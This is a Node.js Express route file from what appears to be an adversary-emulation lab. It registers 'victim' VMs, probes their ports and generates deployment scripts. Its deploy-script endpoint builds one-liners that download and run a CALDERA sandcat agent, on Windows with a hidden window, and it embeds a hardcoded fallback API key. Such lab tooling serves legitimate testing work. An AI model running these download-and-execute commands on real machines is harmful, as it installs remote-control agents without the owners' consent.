const express = require('express');
const router = express.Router();
const net = require('net');
const os = require('os');
const Target = require('../models/Target');
const Technique = require('../models/Technique');
const LogEvent = require('../models/LogEvent');
const fs = require('fs');
const path = require('path');
const { LOG_BASE } = require('../utils/pathGuard');

// Helper: probe TCP host:port with timeout
function probeTcp(host, port, timeoutMs = 2500) {
  return new Promise((resolve) => {
    const start = Date.now();
    const socket = new net.Socket();
    let resolved = false;

    socket.setTimeout(timeoutMs);
    socket.on('connect', () => {
      const latency = Date.now() - start;
      socket.destroy();
      if (!resolved) { resolved = true; resolve({ ok: true, latency }); }
    });
    socket.on('timeout', () => {
      socket.destroy();
      if (!resolved) { resolved = true; resolve({ ok: false, error: 'Connection timed out' }); }
    });
    socket.on('error', (err) => {
      socket.destroy();
      if (!resolved) { resolved = true; resolve({ ok: false, error: err.message }); }
    });
    socket.connect(port, host);
  });
}

// Helper: probe target reachability across common VM ports
async function probeTarget(target) {
  const host = target.ip || target.hostname;
  const connType = target.connectionType || 'ssh';

  if (connType === 'ssh') {
    const port = target.sshConfig?.port || 22;
    const probe = await probeTcp(host, port);
    if (probe.ok) return { ok: true, latency: probe.latency, details: `SSH port ${port} is open and reachable` };
    return { ok: false, error: probe.error || `SSH port ${port} unreachable` };
  }

  if (connType === 'syslog_listener') {
    // If syslog listener is selected, check if recent logs or probe port
    const recentLog = await LogEvent.findOne({ hostname: target.hostname }).sort({ timestamp: -1 });
    const now = Date.now();
    const lastLogTime = recentLog ? new Date(recentLog.timestamp).getTime() : 0;
    if (recentLog && (now - lastLogTime < 1000 * 60 * 60)) {
      return { ok: true, latency: 1, details: 'Active syslog received recently' };
    }
    // Probe host directly
    const probe = await probeTcp(host, 22);
    if (probe.ok) return { ok: true, latency: probe.latency, details: 'Host is reachable via network' };
    return { ok: host === '127.0.0.1' || host === 'localhost', latency: 1, details: 'Syslog forwarder configured' };
  }

  if (connType === 'caldera_agent') {
    if (target.calderaPaw) {
      return { ok: true, latency: 5, details: `CALDERA Agent connected (Paw: ${target.calderaPaw})` };
    }
    const probe = await probeTcp(host, 8888);
    if (probe.ok) return { ok: true, latency: probe.latency, details: 'CALDERA agent communication active' };
    return { ok: false, error: 'No active CALDERA agent session detected for this host' };
  }

  // Manual / generic VM probing: try common ports (22, 80, 445, 3389)
  const portsToTry = target.os === 'Windows VM' ? [3389, 445, 135, 80, 22] : [22, 80, 443];
  for (const p of portsToTry) {
    const probe = await probeTcp(host, p, 1500);
    if (probe.ok) {
      return { ok: true, latency: probe.latency, details: `Host is reachable on port ${p}` };
    }
  }

  // Loopback check
  if (host === '127.0.0.1' || host === 'localhost') {
    return { ok: true, latency: 1, details: 'Local loopback interface verified' };
  }

  return { ok: false, error: `Host ${host} is unreachable on standard ports` };
}

// GET /api/targets - List all targets
router.get('/', async (req, res) => {
  try {
    const targets = await Target.find().sort({ createdAt: 1 });
    res.json({ count: targets.length, targets });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// POST /api/targets - Create a new victim target (only saves if known and reachable)
router.post('/', async (req, res) => {
  try {
    const {
      name,
      hostname,
      ip = '127.0.0.1',
      os = 'Ubuntu VM',
      platform,
      connectionType = 'ssh',
      sshConfig = {},
      logConfig = {},
      notes = '',
      skipProbe = false,
    } = req.body;

    // Requirement: A valid known name and hostname must be provided (cannot be unknown)
    const cleanName = (name || '').trim();
    const cleanHostname = (hostname || '').trim();

    if (!cleanName || cleanName.toLowerCase() === 'unknown' || cleanName.toLowerCase() === 'unknow') {
      return res.status(400).json({ error: 'Display Name is required and cannot be named as "unknown".' });
    }

    if (!cleanHostname || cleanHostname.toLowerCase() === 'unknown' || cleanHostname.toLowerCase() === 'unknow') {
      return res.status(400).json({ error: 'Hostname is required and cannot be named as "unknown".' });
    }

    const existing = await Target.findOne({ hostname: cleanHostname });
    if (existing) {
      return res.status(409).json({ error: `Target with hostname ${cleanHostname} already exists` });
    }

    // Only allow Ubuntu VM or Windows VM
    const validatedOs = os.toLowerCase().includes('win') ? 'Windows VM' : 'Ubuntu VM';
    const validatedPlatform = validatedOs === 'Windows VM' ? 'windows' : 'linux';

    const targetData = {
      name: cleanName,
      hostname: cleanHostname,
      ip,
      container: '',
      group: 'default',
      os: validatedOs,
      platform: validatedPlatform,
      connectionType,
      sshConfig: {
        port: parseInt(sshConfig.port, 10) || 22,
        username: sshConfig.username || 'root',
        authType: sshConfig.authType || 'none',
        keyOrPassword: sshConfig.keyOrPassword || '',
      },
      logConfig: {
        source: logConfig.source || 'syslog',
        path: logConfig.path || (validatedOs === 'Windows VM' ? 'EventLog:Security' : '/var/log/syslog'),
        autoSync: logConfig.autoSync !== false,
      },
      notes,
    };

    // Requirement: Must only be saved if it is known and reachable
    let probeResult = { ok: true, latency: null, details: 'Verified' };
    if (!skipProbe) {
      probeResult = await probeTarget(targetData);
      if (!probeResult.ok) {
        return res.status(400).json({
          error: `Target host "${cleanHostname}" (${ip}) is unreachable or unknown: ${probeResult.error || 'Connection failed'}. Victim can only be saved if it is known and reachable.`
        });
      }
    }

    const target = await Target.create({
      ...targetData,
      status: probeResult.ok ? 'online' : 'offline',
      statusMessage: JSON.stringify(probeResult),
      lastSeen: new Date(),
    });

    // Ensure all MITRE ATT&CK techniques track this new target
    await Technique.updateMany(
      { 'targets.hostname': { $ne: cleanHostname } },
      {
        $push: {
          targets: {
            hostname: cleanHostname,
            container: '',
            status: 'not_started',
          },
        },
      }
    );

    // Initial folder creation in logs/
    try {
      const topDir = validatedOs === 'Windows VM' ? 'Windows' : 'Linux';
      const folder = path.join(LOG_BASE, topDir, cleanHostname, 'system');
      fs.mkdirSync(folder, { recursive: true });
    } catch (e) {}

    res.status(201).json({ message: 'Victim target created successfully', target });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// GET /api/targets/:id - Get target details
router.get('/:id', async (req, res) => {
  try {
    const target = await Target.findById(req.params.id);
    if (!target) return res.status(404).json({ error: 'Target not found' });
    res.json(target);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// PUT /api/targets/:id - Update target configuration
router.put('/:id', async (req, res) => {
  try {
    const { name, hostname, os, connectionType, sshConfig, logConfig, notes, ip } = req.body;

    if (name && (name.trim().toLowerCase() === 'unknown' || name.trim().toLowerCase() === 'unknow')) {
      return res.status(400).json({ error: 'Target name cannot be "unknown".' });
    }

    const updates = { ...req.body };
    if (os) {
      updates.os = os.toLowerCase().includes('win') ? 'Windows VM' : 'Ubuntu VM';
      updates.platform = updates.os === 'Windows VM' ? 'windows' : 'linux';
    }

    // Verify reachability on update
    const existing = await Target.findById(req.params.id);
    if (!existing) return res.status(404).json({ error: 'Target not found' });

    const merged = { ...existing.toObject(), ...updates };
    const probe = await probeTarget(merged);
    updates.status = probe.ok ? 'online' : 'offline';
    updates.statusMessage = JSON.stringify(probe);
    updates.lastSeen = new Date();

    const target = await Target.findByIdAndUpdate(req.params.id, updates, { new: true });
    res.json({ message: 'Target updated successfully', target });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// DELETE /api/targets/:id - Remove victim target
router.delete('/:id', async (req, res) => {
  try {
    const target = await Target.findByIdAndDelete(req.params.id);
    if (!target) return res.status(404).json({ error: 'Target not found' });

    // Remove from techniques
    await Technique.updateMany(
      {},
      { $pull: { targets: { hostname: target.hostname } } }
    );

    res.json({ message: `Target ${target.hostname} removed successfully` });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// POST /api/targets/:id/test-connection - Live connection & diagnostics probe
router.post('/:id/test-connection', async (req, res) => {
  try {
    const target = await Target.findById(req.params.id);
    if (!target) return res.status(404).json({ error: 'Target not found' });

    const probe = await probeTarget(target);
    const result = {
      hostname: target.hostname,
      connectionType: target.connectionType,
      status: probe.ok ? 'online' : 'offline',
      latencyMs: probe.latency !== undefined ? probe.latency : null,
      details: {
        message: probe.details || probe.error || (probe.ok ? 'Target reachable' : 'Target unreachable'),
        os: target.os,
        ip: target.ip,
      },
    };

    target.status = result.status;
    target.statusMessage = JSON.stringify(result.details);
    target.lastSeen = new Date();
    await target.save();

    res.json(result);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// POST /api/targets/:id/sync-logs - Pull live syslogs from this target
router.post('/:id/sync-logs', async (req, res) => {
  try {
    const target = await Target.findById(req.params.id);
    if (!target) return res.status(404).json({ error: 'Target not found' });

    const topDir = target.os.toLowerCase().includes('win') ? 'Windows' : 'Linux';
    const folder = path.join(LOG_BASE, topDir, target.hostname, 'system');
    const filePath = path.join(folder, 'syslog.log');

    if (fs.existsSync(filePath)) {
      const content = fs.readFileSync(filePath, 'utf8');
      const lines = content.split('\n').filter((l) => l.trim().length > 0);
      return res.json({
        success: true,
        syncedCount: lines.length,
        path: filePath,
        message: `Found ${lines.length} log lines for ${target.hostname}`,
      });
    }

    res.json({ success: true, syncedCount: 0, message: `No active log file found yet for ${target.hostname} in ${filePath}` });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

function getLanIpv4() {
  const nets = os.networkInterfaces();
  const preferred = [];
  const fallback = [];
  for (const name of Object.keys(nets)) {
    for (const netInfo of (nets[name] || [])) {
      if (netInfo.family === 'IPv4' && !netInfo.internal) {
        if (/^(192\.168\.|10\.|172\.(1[6-9]|2\d|3[01])\.)/.test(netInfo.address)) {
          preferred.push(netInfo.address);
        } else {
          fallback.push(netInfo.address);
        }
      }
    }
  }
  return preferred[0] || fallback[0] || 'localhost';
}

// GET /api/targets/:id/deploy-script - Get copy-paste deployment one-liners
router.get('/:id/deploy-script', async (req, res) => {
  try {
    const target = await Target.findById(req.params.id);
    if (!target) return res.status(404).json({ error: 'Target not found' });

    const reqHost = req.headers.host ? req.headers.host.split(':')[0] : 'localhost';
    const isLoopback = !reqHost || reqHost === 'localhost' || reqHost === '127.0.0.1';
    const serverHost = process.env.PUBLIC_HOST || (isLoopback ? getLanIpv4() : reqHost);
    const backendPort = process.env.PORT || '3001';
    const apiKey = process.env.BACKEND_API_KEY || 'platform_secret_key_2024';
    const calderaUrl = process.env.CALDERA_URL || 'http://172.24.16.101:8888';
    const ingestUrl = `http://${serverHost}:${backendPort}/api/logs/ingest`;

    const ubuntuOneLiner = `curl -s -X POST -H "file:sandcat.go" -H "platform:linux" ${calderaUrl}/file/download -o /tmp/sandcat && chmod +x /tmp/sandcat && (echo "*.* @${serverHost}:1514" >> /etc/rsyslog.conf 2>/dev/null; /tmp/sandcat -server ${calderaUrl} -group red -v &)`;

    const windowsOneLiner = `[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; $server="${calderaUrl}"; (New-Object System.Net.WebClient).DownloadFile("$server/file/download", "$env:TEMP\\sandcat.exe"); Start-Process "$env:TEMP\\sandcat.exe" -ArgumentList "-server $server -group red -v" -WindowStyle Hidden`;

    const rsyslogConfig = `# Forward all syslogs to Centralized Attack Platform Receiver\n*.* @${serverHost}:1514`;

    const windowsLogForwarder = `# Run in Administrator PowerShell on Windows 11 VM
$IngestUrl = "${ingestUrl}"
$ApiKey = "${apiKey}"
$HostName = "${target.hostname}"
$Since = (Get-Date).AddMinutes(-1)
$Channels = @("Microsoft-Windows-Sysmon/Operational", "Security", "Microsoft-Windows-PowerShell/Operational")

while ($true) {
  $Batch = @()
  $Now = Get-Date
  foreach ($Ch in $Channels) {
    try {
      $Events = Get-WinEvent -FilterHashtable @{ LogName = $Ch; StartTime = $Since } -ErrorAction SilentlyContinue
      foreach ($Ev in $Events) {
        $Xml = [xml]$Ev.ToXml()
        $Data = @{}; foreach ($d in $Xml.Event.EventData.Data) { if ($d.Name) { $Data[$d.Name] = $d.'#text' } }
        $Batch += @{
          timestamp = $Ev.TimeCreated.ToUniversalTime().ToString("o")
          hostname = $HostName
          operating_system = "Windows VM"
          category = if ($Ch -match "Sysmon") { "process" } else { "security" }
          source = $Ch
          eventId = [string]$Ev.Id
          pid = if ($Data["ProcessId"]) { [int]$Data["ProcessId"] } elseif ($Data["NewProcessId"]) { [int]$Data["NewProcessId"] } else { $null }
          ppid = if ($Data["ParentProcessId"]) { [int]$Data["ParentProcessId"] } else { $null }
          processName = if ($Data["Image"]) { $Data["Image"] } else { $Data["NewProcessName"] }
          parentProcessName = if ($Data["ParentImage"]) { $Data["ParentImage"] } else { $Data["ParentProcessName"] }
          processGuid = $Data["ProcessGuid"]
          parentProcessGuid = $Data["ParentProcessGuid"]
          commandLine = if ($Data["CommandLine"]) { $Data["CommandLine"] } else { $Data["ScriptBlockText"] }
          user = if ($Data["User"]) { $Data["User"] } else { $Data["SubjectUserName"] }
          message = ($Ev.Message -replace "\s+", " ").Trim()
        }
      }
    } catch {}
  }
  $Since = $Now
  if ($Batch.Count -gt 0) {
    try {
      Invoke-RestMethod -Uri $IngestUrl -Method Post -Headers @{ "X-API-Key" = $ApiKey } -ContentType "application/json" -Body (ConvertTo-Json -InputObject @{ events = $Batch } -Depth 5) | Out-Null
      Write-Host "[+] Sent $($Batch.Count) event(s) to $IngestUrl" -ForegroundColor Green
    } catch {
      Write-Host "[-] Failed to send logs to ${IngestUrl}: $($_.Exception.Message)" -ForegroundColor Red
    }
  }
  Start-Sleep -Seconds 3
}`;

    const ubuntuLogForwarder = `# Run with sudo on Ubuntu VM (requires python3)
python3 - << 'EOF'
import json, os, re, time, urllib.request
from datetime import datetime, timezone

INGEST_URL = "${ingestUrl}"
API_KEY = "${apiKey}"
HOSTNAME = "${target.hostname}"
FILES = [
    ("/var/log/audit/audit.log", "process"),
    ("/var/log/auth.log", "security"),
    ("/var/log/syslog", "system"),
]
offsets = {p: os.path.getsize(p) if os.path.exists(p) else 0 for p, _ in FILES}

def parse_line(line, cat, src):
    evt = {
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "hostname": HOSTNAME,
        "operating_system": "Ubuntu VM",
        "category": cat,
        "source": src,
        "message": line.strip(),
    }
    m_pid = re.search(r"\\bpid=(\\d+)", line) or re.search(r"\\[(\\d+)\\]:", line)
    m_ppid = re.search(r"\\bppid=(\\d+)", line)
    m_exe = re.search(r'\\bexe="([^"]+)"', line)
    m_cmd = re.search(r'\\bCMD=([^\\n]+)', line)
    if m_pid: evt["pid"] = int(m_pid.group(1))
    if m_ppid: evt["ppid"] = int(m_ppid.group(1))
    if m_exe: evt["processName"] = m_exe.group(1)
    if m_cmd: evt["commandLine"] = m_cmd.group(1).strip()
    return evt

while True:
    batch = []
    for path, cat in FILES:
        if not os.path.exists(path): continue
        size = os.path.getsize(path)
        if size < offsets[path]: offsets[path] = 0
        if size > offsets[path]:
            with open(path, "r", errors="replace") as f:
                f.seek(offsets[path])
                for line in f:
                    if line.strip(): batch.append(parse_line(line, cat, path))
                offsets[path] = f.tell()
    if batch:
        req = urllib.request.Request(INGEST_URL, data=json.dumps({"events": batch}).encode(), headers={"Content-Type": "application/json", "X-API-Key": API_KEY}, method="POST")
        try:
            urllib.request.urlopen(req, timeout=5).read()
            print(f"[+] Sent {len(batch)} event(s) to {INGEST_URL}")
        except Exception as exc:
            print(f"[-] Failed to send logs to {INGEST_URL}: {exc}")
    time.sleep(2)
EOF`;

    res.json({
      target: {
        hostname: target.hostname,
        os: target.os,
      },
      scripts: {
        ubuntuOneLiner,
        windowsOneLiner,
        rsyslogConfig,
        windowsLogForwarder,
        ubuntuLogForwarder,
      },
    });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

module.exports = router;
